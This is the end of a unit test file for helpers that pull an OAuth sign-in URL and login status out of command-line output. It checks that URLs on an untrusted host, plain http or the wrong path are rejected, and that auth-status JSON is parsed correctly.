        expect(signInUrlOf('visit: https://evil.example.com/oauth/authorize?x=1')).toBeUndefined();
        expect(signInUrlOf('visit: http://claude.ai/oauth/authorize?x=1')).toBeUndefined();
        expect(signInUrlOf('visit: https://claude.ai/somewhere')).toBeUndefined();
        expect(
            authStatusOf(
                '{"loggedIn":true,"authMethod":"claude.ai","email":"a@example.com","orgId":"o","subscriptionType":"max"}',
            ),
        ).toEqual({ loggedIn: true, email: 'a@example.com', plan: 'max' });
        expect(authStatusOf('{"loggedIn":true,"authMethod":"api_key"}')).toEqual({ loggedIn: false });
        expect(authStatusOf('not json')).toBeUndefined();
    });
});
